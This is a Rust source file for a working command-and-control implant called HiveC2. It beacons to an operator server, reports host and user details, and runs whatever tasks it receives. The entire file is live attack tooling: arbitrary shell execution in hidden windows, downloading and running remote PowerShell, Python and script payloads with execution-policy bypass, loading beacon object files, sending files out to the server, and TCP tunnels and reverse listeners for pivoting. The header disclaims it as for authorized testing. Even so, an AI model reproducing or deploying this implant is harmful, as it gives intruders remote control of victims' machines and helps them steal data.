// hivec2-agent.rs — the HiveC2 agent for the Rust reimplementation.
//
// This is a functional lab-grade implant: it beacons to an HiveC2 HTTP
// listener, registers itself, polls for tasks, executes them and posts the
// results back. It is deliberately plain (no persistence, no evasion, no
// injection) and is meant for authorized testing only.
//
// The listener URL/key are appended to the generated executable as a config
// trailer ("HVC2CFG1" + u64 LE length + JSON). `hivec2-server`'s
// /agent/generate produces such a binary.

use serde_json::{json, Value};
use std::io::{Read, Write};
use std::net::TcpStream;
use std::process::Command;
use std::time::Duration;

#[path = "../agent/bof_support.rs"]
mod bof_support;

use std::collections::HashMap;
use std::sync::Mutex;

/// Active tunnel streams: stream_id -> connected socket.
static TUNNELS: Mutex<Option<HashMap<String, TcpStream>>> = Mutex::new(None);

fn tunnels_with<T>(f: impl FnOnce(&mut HashMap<String, TcpStream>) -> T) -> T {
    let mut g = TUNNELS.lock().unwrap_or_else(|e| e.into_inner());
    if g.is_none() {
        *g = Some(HashMap::new());
    }
    f(g.as_mut().unwrap())
}

#[derive(Debug, Clone, serde::Deserialize)]
struct Config {
    url: String,
    key: String,
    #[serde(default)]
    listener: String,
    #[serde(default = "def_sleep")]
    sleep: u64,
    #[serde(default)]
    jitter: u64,
    #[serde(default)]
    name: String,
}

fn def_sleep() -> u64 {
    2
}

fn load_config() -> Option<Config> {
    let exe = std::env::current_exe().ok()?;
    let data = std::fs::read(exe).ok()?;
    let marker = b"HVC2CFG1";
    let mlen = marker.len();
    let pos = data.windows(mlen).rposition(|w| w == marker)?;
    if pos + mlen + 8 > data.len() {
        return None;
    }
    let mut lenb = [0u8; 8];
    lenb.copy_from_slice(&data[pos + mlen..pos + mlen + 8]);
    let len = u64::from_le_bytes(lenb) as usize;
    if pos + mlen + 8 + len > data.len() {
        return None;
    }
    serde_json::from_slice(&data[pos + mlen + 8..pos + mlen + 8 + len]).ok()
}

// ===================== tiny HTTP/1.1 client =====================

struct HttpResp {
    status: u16,
    body: Vec<u8>,
}

fn dechunk(data: &[u8]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut p = 0;
    while p < data.len() {
        let line_end = match data[p..].windows(2).position(|w| w == b"\r\n") {
            Some(e) => p + e,
            None => break,
        };
        let size_str = String::from_utf8_lossy(&data[p..line_end]);
        let size = usize::from_str_radix(size_str.trim().split(';').next().unwrap_or("0"), 16).unwrap_or(0);
        p = line_end + 2;
        if size == 0 {
            break;
        }
        if p + size > data.len() {
            out.extend_from_slice(&data[p..]);
            break;
        }
        out.extend_from_slice(&data[p..p + size]);
        p += size + 2;
    }
    out
}

fn http_request(
    base: &str,
    method: &str,
    path: &str,
    key: &str,
    body: Option<&[u8]>,
) -> std::io::Result<HttpResp> {
    let rest = base.strip_prefix("http://").unwrap_or(base);
    let hostport = rest.split('/').next().unwrap_or(rest);
    let addr = if hostport.contains(':') {
        hostport.to_string()
    } else {
        format!("{}:80", hostport)
    };
    let mut s = TcpStream::connect(&addr)?;
    s.set_read_timeout(Some(Duration::from_secs(60)))?;
    s.set_write_timeout(Some(Duration::from_secs(30)))?;
    let mut req = format!(
        "{} {} HTTP/1.1\r\nHost: {}\r\nX-Agent-Key: {}\r\nConnection: close\r\n",
        method, path, hostport, key
    );
    if let Some(b) = body {
        req.push_str(&format!(
            "Content-Type: application/json\r\nContent-Length: {}\r\n",
            b.len()
        ));
    }
    req.push_str("\r\n");
    s.write_all(req.as_bytes())?;
    if let Some(b) = body {
        s.write_all(b)?;
    }
    let mut resp = Vec::new();
    s.read_to_end(&mut resp)?;
    let split = resp
        .windows(4)
        .position(|w| w == b"\r\n\r\n")
        .map(|p| p + 4)
        .unwrap_or(resp.len());
    let head = String::from_utf8_lossy(&resp[..split]).to_string();
    let mut body = resp[split..].to_vec();
    let status = head
        .lines()
        .next()
        .and_then(|l| l.split_whitespace().nth(1))
        .and_then(|c| c.parse().ok())
        .unwrap_or(0);
    if head.to_lowercase().contains("transfer-encoding: chunked") {
        body = dechunk(&body);
    }
    Ok(HttpResp { status, body })
}

// ===================== system info =====================

fn hostname() -> String {
    std::env::var("COMPUTERNAME").unwrap_or_else(|_| "unknown".into())
}

fn username() -> String {
    std::env::var("USERNAME").unwrap_or_else(|_| "unknown".into())
}

fn local_ip() -> String {
    // No packet is sent for a UDP connect; the kernel just picks the source.
    std::net::UdpSocket::bind("0.0.0.0:0")
        .and_then(|s| {
            s.connect("8.8.8.8:53")?;
            s.local_addr()
        })
        .map(|a| a.ip().to_string())
        .unwrap_or_else(|_| "127.0.0.1".into())
}

// ===================== task execution =====================

struct ExecResult {
    output: String,
    status: &'static str,
    download: Option<(String, Vec<u8>)>,
}

/// Console output on Windows uses the OEM code page (e.g. CP866), not UTF-8.
fn decode_console(b: &[u8]) -> String {
    if let Ok(s) = std::str::from_utf8(b) {
        return s.to_string();
    }
    #[cfg(windows)]
    unsafe {
        #[link(name = "kernel32")]
        extern "system" {
            fn MultiByteToWideChar(cp: u32, flags: u32, s: *const u8, len: i32, out: *mut u16, outlen: i32) -> i32;
            fn GetOEMCP() -> u32;
        }
        let cp = GetOEMCP();
        let n = MultiByteToWideChar(cp, 0, b.as_ptr(), b.len() as i32, std::ptr::null_mut(), 0);
        if n > 0 {
            let mut w = vec![0u16; n as usize];
            MultiByteToWideChar(cp, 0, b.as_ptr(), b.len() as i32, w.as_mut_ptr(), n);
            return String::from_utf16_lossy(&w);
        }
    }
    String::from_utf8_lossy(b).to_string()
}

fn result_from(out: std::io::Result<std::process::Output>) -> ExecResult {
    match out {
        Ok(o) => {
            let mut text = decode_console(&o.stdout);
            text.push_str(&decode_console(&o.stderr));
            if text.is_empty() {
                text = format!("[exit {}]", o.status.code().unwrap_or(-1));
            }
            ExecResult { output: text, status: "ok", download: None }
        }
        Err(e) => ExecResult { output: format!("error: {}", e), status: "error", download: None },
    }
}

fn run_program(program: &str, args: &[&str], cwd: &std::path::Path) -> ExecResult {
    #[cfg(windows)]
    {
        let mut cmd = Command::new(program);
        cmd.args(args).current_dir(cwd);
        // CREATE_NO_WINDOW: a C2 agent must not pop consoles.
        use std::os::windows::process::CommandExt;
        cmd.creation_flags(0x0800_0000);
        result_from(cmd.output())
    }
    #[cfg(not(windows))]
    {
        result_from(Command::new(program).args(args).current_dir(cwd).output())
    }
}

fn run_shell(cmd: &str, cwd: &mut std::path::PathBuf) -> ExecResult {
    #[cfg(windows)]
    {
        run_program("cmd", &["/C", cmd], cwd)
    }
    #[cfg(not(windows))]
    {
        run_program("sh", &["-c", cmd], cwd)
    }
}

fn fetch_file(cfg: &Config, file_id: &str) -> Result<Vec<u8>, String> {
    let r = http_request(cfg.url.as_str(), "GET", &format!("/file/{}", file_id), &cfg.key, None)
        .map_err(|e| format!("fetch failed: {}", e))?;
    if r.status != 200 {
        return Err(format!("fetch failed: HTTP {}", r.status));
    }
    Ok(r.body)
}

fn run_script(cfg: &Config, file_id: &str, name: &str, extra: &str, cwd: &mut std::path::PathBuf) -> ExecResult {
    let data = match fetch_file(cfg, file_id) {
        Ok(d) => d,
        Err(e) => return ExecResult { output: e, status: "error", download: None },
    };
    let ext = std::path::Path::new(name)
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_lowercase();
    let dir = std::env::temp_dir().join("adx_scripts");
    let _ = std::fs::create_dir_all(&dir);
    let path = dir.join(format!("{}_{}", file_id, name));
    if let Err(e) = std::fs::write(&path, &data) {
        return ExecResult { output: format!("write script: {}", e), status: "error", download: None };
    }
    let p = path.to_string_lossy().to_string();
    let mut argv: Vec<&str> = extra.split_whitespace().collect();
    let res = match ext.as_str() {
        "ps1" => {
            let mut a = vec!["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", &p];
            a.append(&mut argv);
            run_program("powershell", &a, cwd)
        }
        "py" => {
            let mut a = vec![p.as_str()];
            a.append(&mut argv);
            run_program("python", &a, cwd)
        }
        "js" | "vbs" => {
            let mut a = vec!["//nologo", p.as_str()];
            a.append(&mut argv);
            run_program("cscript", &a, cwd)
        }
        "bat" | "cmd" => {
            let cmdline = format!("\"{}\" {}", p, extra);
            run_shell(&cmdline, cwd)
        }
        _ => {
            let cmdline = format!("\"{}\" {}", p, extra);
            run_shell(&cmdline, cwd)
        }
    };
    res
}

fn execute(cfg: &Config, task: &Value, cwd: &mut std::path::PathBuf, agent_id: &str) -> ExecResult {
    let cmdline = task.get("cmdline").and_then(|v| v.as_str()).unwrap_or("").trim().to_string();
    let _data = task.get("data").cloned().unwrap_or(json!({}));
    let (verb, rest) = match cmdline.split_once(' ') {
        Some((v, r)) => (v, r.trim()),
        None => (cmdline.as_str(), ""),
    };
    match verb.to_lowercase().as_str() {
        "shell" | "run" => run_shell(rest, cwd),
        "cd" => {
            let target = if rest.is_empty() { std::env::var("USERPROFILE").unwrap_or_else(|_| "C:\\".into()) } else { rest.to_string() };
            match std::env::set_current_dir(&target) {
                Ok(_) => {
                    *cwd = std::env::current_dir().unwrap_or_else(|_| cwd.clone());
                    ExecResult { output: cwd.to_string_lossy().to_string(), status: "ok", download: None }
                }
                Err(e) => ExecResult { output: format!("cd: {}", e), status: "error", download: None },
            }
        }
        "pwd" => ExecResult { output: cwd.to_string_lossy().to_string(), status: "ok", download: None },
        "ls" | "dir" => {
            let target = if rest.is_empty() { cwd.clone() } else { std::path::PathBuf::from(rest) };
            let mut out = String::new();
            match std::fs::read_dir(&target) {
                Ok(rd) => {
                    for e in rd.flatten() {
                        let md = e.metadata();
                        let size = md.as_ref().map(|m| m.len()).unwrap_or(0);
                        out.push_str(&format!("{:>10}  {}\n", size, e.file_name().to_string_lossy()));
                    }
                    ExecResult { output: out, status: "ok", download: None }
                }
                Err(e) => ExecResult { output: format!("ls: {}", e), status: "error", download: None },
            }
        }
        "cat" | "type" => match std::fs::read(rest) {
            Ok(d) => ExecResult { output: String::from_utf8_lossy(&d).to_string(), status: "ok", download: None },
            Err(e) => ExecResult { output: format!("cat: {}", e), status: "error", download: None },
        },
        "rm" | "del" => match std::fs::remove_file(rest) {
            Ok(_) => ExecResult { output: format!("removed {}", rest), status: "ok", download: None },
            Err(e) => ExecResult { output: format!("rm: {}", e), status: "error", download: None },
        },
        "mkdir" => match std::fs::create_dir_all(rest) {
            Ok(_) => ExecResult { output: format!("created {}", rest), status: "ok", download: None },
            Err(e) => ExecResult { output: format!("mkdir: {}", e), status: "error", download: None },
        },
        "ps" => run_shell("tasklist", cwd),
        "whoami" => ExecResult {
            output: format!("{}\\{}", std::env::var("USERDOMAIN").unwrap_or_default(), username()),
            status: "ok",
            download: None,
        },
        "sysinfo" => ExecResult {
            output: format!(
                "agent:      {}\nlistener:   {}\npid:        {}\ncomputer:   {}\nuser:       {}\nlocal ip:   {}\ncwd:        {}\nos:         {}\n",
                cfg.name,
                cfg.listener,
                std::process::id(),
                hostname(),
                username(),
                local_ip(),
                cwd.to_string_lossy(),
                std::env::consts::OS
            ),
            status: "ok",
            download: None,
        },
        "download" => match std::fs::read(rest) {
            Ok(d) => {
                let name = std::path::Path::new(rest)
                    .file_name()
                    .map(|n| n.to_string_lossy().to_string())
                    .unwrap_or_else(|| "download.bin".into());
                ExecResult { output: format!("{} bytes", d.len()), status: "ok", download: Some((name, d)) }
            }
            Err(e) => ExecResult { output: format!("download: {}", e), status: "error", download: None },
        },
        "upload" => {
            let mut it = rest.splitn(2, ' ');
            let file_id = it.next().unwrap_or("");
            let dest = it.next().unwrap_or("");
            if file_id.is_empty() || dest.is_empty() {
                return ExecResult { output: "usage: upload <file_id> <dest>".into(), status: "error", download: None };
            }
            match fetch_file(cfg, file_id).and_then(|d| std::fs::write(dest, &d).map_err(|e| e.to_string())) {
                Ok(_) => ExecResult { output: format!("uploaded to {}", dest), status: "ok", download: None },
                Err(e) => ExecResult { output: format!("upload: {}", e), status: "error", download: None },
            }
        }
        "axscript" => {
            let mut it = rest.splitn(3, ' ');
            let file_id = it.next().unwrap_or("");
            let name = it.next().unwrap_or("script.ps1");
            let extra = it.next().unwrap_or("");
            run_script(cfg, file_id, name, extra, cwd)
        }
        "bof" => {
            let mut it = rest.splitn(2, ' ');
            let file_id = it.next().unwrap_or("");
            let extra = it.next().unwrap_or("");
            match fetch_file(cfg, file_id) {
                Ok(d) => bof_support::run_bof(&d, extra),
                Err(e) => ExecResult { output: e, status: "error", download: None },
            }
        }
        "exit" | "quit" => std::process::exit(0),
        "tunnel_open" => {
            let mut it = rest.splitn(3, ' ');
            let sid = it.next().unwrap_or("").to_string();
            let host = it.next().unwrap_or("").to_string();
            let port: u16 = it.next().and_then(|p| p.parse().ok()).unwrap_or(0);
            match TcpStream::connect((host.as_str(), port)) {
                Ok(stream) => match stream.try_clone() {
                    Ok(mut rs) => {
                        tunnels_with(|m| { m.insert(sid.clone(), stream); });
                        let sid_out = sid.clone();
                        let url = cfg.url.clone();
                        let key = cfg.key.clone();
                        let aid = agent_id.to_string();
                        std::thread::spawn(move || {
                            use base64::Engine as _;
                            let mut buf = [0u8; 8192];
                            loop {
                                match rs.read(&mut buf) {
                                    Ok(0) | Err(_) => break,
                                    Ok(n) => {
                                        let body = json!({"agent_id": aid, "stream_id": sid.as_str(), "event": "data",
                                            "data_b64": base64::engine::general_purpose::STANDARD.encode(&buf[..n])});
                                        let _ = http_request(&url, "POST", "/tunnel", &key, Some(body.to_string().as_bytes()));
                                    }
                                }
                            }
                            let body = json!({"agent_id": aid, "stream_id": sid.as_str(), "event": "close"});
                            let _ = http_request(&url, "POST", "/tunnel", &key, Some(body.to_string().as_bytes()));
                        });
                        ExecResult { output: format!("stream {} -> {}:{}", sid_out, host, port), status: "ok", download: None }
                    }
                    Err(e) => ExecResult { output: format!("tunnel clone: {}", e), status: "error", download: None },
                },
                Err(e) => ExecResult { output: format!("tunnel connect {}:{}: {}", host, port, e), status: "error", download: None },
            }
        }
        "tunnel_data" => {
            use base64::Engine as _;
            let mut it = rest.splitn(2, ' ');
            let sid = it.next().unwrap_or("");
            let data = it.next().unwrap_or("");
            match base64::engine::general_purpose::STANDARD.decode(data.as_bytes()) {
                Ok(bytes) => tunnels_with(|m| match m.get_mut(sid) {
                    Some(stream) => match stream.write_all(&bytes) {
                        Ok(_) => ExecResult { output: String::new(), status: "ok", download: None },
                        Err(e) => ExecResult { output: format!("tunnel write: {}", e), status: "error", download: None },
                    },
                    None => ExecResult { output: format!("unknown stream {}", sid), status: "error", download: None },
                }),
                Err(_) => ExecResult { output: "bad base64".into(), status: "error", download: None },
            }
        }
        "tunnel_close" => {
            tunnels_with(|m| {
                if let Some(s) = m.remove(rest) {
                    let _ = s.shutdown(std::net::Shutdown::Both);
                }
            });
            ExecResult { output: String::new(), status: "ok", download: None }
        }
        "tunnel_listen" => {
            let mut it = rest.splitn(2, ' ');
            let tunnel_id = it.next().unwrap_or("").to_string();
            let port: u16 = it.next().and_then(|p| p.parse().ok()).unwrap_or(0);
            match std::net::TcpListener::bind(("0.0.0.0", port)) {
                Ok(l) => {
                    let url = cfg.url.clone();
                    let key = cfg.key.clone();
                    let aid = agent_id.to_string();
                    std::thread::spawn(move || {
                        for stream in l.incoming().flatten() {
                            let mut rs = match stream.try_clone() { Ok(c) => c, Err(_) => continue };
                            let sid = format!("{:x}", std::time::SystemTime::now()
                                .duration_since(std::time::UNIX_EPOCH).map(|d| d.as_nanos()).unwrap_or(0));
                            tunnels_with(|m| { m.insert(sid.clone(), stream); });
                            let body = json!({"agent_id": aid, "stream_id": sid, "event": "incoming", "tunnel_id": tunnel_id});
                            let _ = http_request(&url, "POST", "/tunnel", &key, Some(body.to_string().as_bytes()));
                            let url2 = url.clone();
                            let key2 = key.clone();
                            let aid2 = aid.clone();
                            let sid2 = sid.clone();
                            std::thread::spawn(move || {
                                use base64::Engine as _;
                                let mut buf = [0u8; 8192];
                                loop {
                                    match rs.read(&mut buf) {
                                        Ok(0) | Err(_) => break,
                                        Ok(n) => {
                                            let body = json!({"agent_id": aid2, "stream_id": sid2, "event": "data",
                                                "data_b64": base64::engine::general_purpose::STANDARD.encode(&buf[..n])});
                                            let _ = http_request(&url2, "POST", "/tunnel", &key2, Some(body.to_string().as_bytes()));
                                        }
                                    }
                                }
                                let body = json!({"agent_id": aid2, "stream_id": sid2, "event": "close"});
                                let _ = http_request(&url2, "POST", "/tunnel", &key2, Some(body.to_string().as_bytes()));
                            });
                        }
                    });
                    ExecResult { output: format!("reverse listener on port {}", port), status: "ok", download: None }
                }
                Err(e) => ExecResult { output: format!("tunnel listen {}: {}", port, e), status: "error", download: None },
            }
        }
        _ => run_shell(&cmdline, cwd),
    }
}

// ===================== main loop =====================

fn main() {
    let cfg = match load_config() {
        Some(c) => c,
        None => {
            eprintln!("no embedded config: generate this agent from hivec2-server (/agent/generate)");
            std::process::exit(1);
        }
    };
    let exe_name = std::env::current_exe()
        .ok()
        .and_then(|p| p.file_name().map(|n| n.to_string_lossy().to_string()))
        .unwrap_or_else(|| "hivec2-agent.exe".into());
    let reg_body = json!({
        "name": cfg.name,
        "username": username(),
        "computer": hostname(),
        "domain": std::env::var("USERDOMAIN").unwrap_or_default(),
        "os": std::env::consts::OS,
        "arch": std::env::consts::ARCH,
        "pid": std::process::id(),
        "process": exe_name,
        "internal_ip": local_ip(),
        "agent_type": "HiveAgent",
    });
    let reg = match http_request(&cfg.url, "POST", "/register", &cfg.key, Some(reg_body.to_string().as_bytes())) {
        Ok(r) => r,
        Err(e) => {
            eprintln!("register failed: {}", e);
            std::process::exit(1);
        }
    };
    let reg_json: Value = serde_json::from_slice(&reg.body).unwrap_or(json!({}));
    let agent_id = match reg_json.get("agent_id").and_then(|v| v.as_str()) {
        Some(id) => id.to_string(),
        None => {
            eprintln!("register rejected: {}", String::from_utf8_lossy(&reg.body));
            std::process::exit(1);
        }
    };
    let sleep = reg_json.get("sleep").and_then(|v| v.as_u64()).unwrap_or(cfg.sleep).max(1);
    let jitter = reg_json.get("jitter").and_then(|v| v.as_u64()).unwrap_or(cfg.jitter);

    let mut cwd = std::env::current_dir().unwrap_or_else(|_| std::path::PathBuf::from("C:\\"));
    loop {
        let path = format!("/tasks?agent_id={}", agent_id);
        match http_request(&cfg.url, "GET", &path, &cfg.key, None) {
            Ok(r) if r.status == 200 => {
                let v: Value = serde_json::from_slice(&r.body).unwrap_or(json!({}));
                if let Some(tasks) = v.get("tasks").and_then(|t| t.as_array()) {
                    for task in tasks {
                        let task_id = task.get("task_id").and_then(|v| v.as_str()).unwrap_or("").to_string();
                        let res = execute(&cfg, task, &mut cwd, &agent_id);
                        let mut body = json!({
                            "agent_id": agent_id,
                            "task_id": task_id,
                            "status": res.status,
                            "output": res.output,
                        });
                        if let Some((name, data)) = res.download {
                            use base64::Engine as _;
                            body["download"] = json!({
                                "name": name,
                                "data_b64": base64::engine::general_purpose::STANDARD.encode(data),
                            });
                        }
                        let _ = http_request(&cfg.url, "POST", "/result", &cfg.key, Some(body.to_string().as_bytes()));
                    }
                }
            }
            Ok(_) => {}
            Err(_) => {}
        }
        // Sleep with jitter (percent); poll fast while tunnel streams are open.
        let tunneling = tunnels_with(|m| !m.is_empty());
        if tunneling {
            std::thread::sleep(Duration::from_millis(100));
        } else {
            let base = sleep * 1000;
            let j = if jitter > 0 { rand_jitter(base, jitter) } else { 0 };
            std::thread::sleep(Duration::from_millis(base + j));
        }
    }
}

fn rand_jitter(base_ms: u64, jitter_pct: u64) -> u64 {
    let span = base_ms * jitter_pct / 100;
    if span == 0 {
        return 0;
    }
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.subsec_nanos() as u64)
        .unwrap_or(12345);
    nanos % span
}
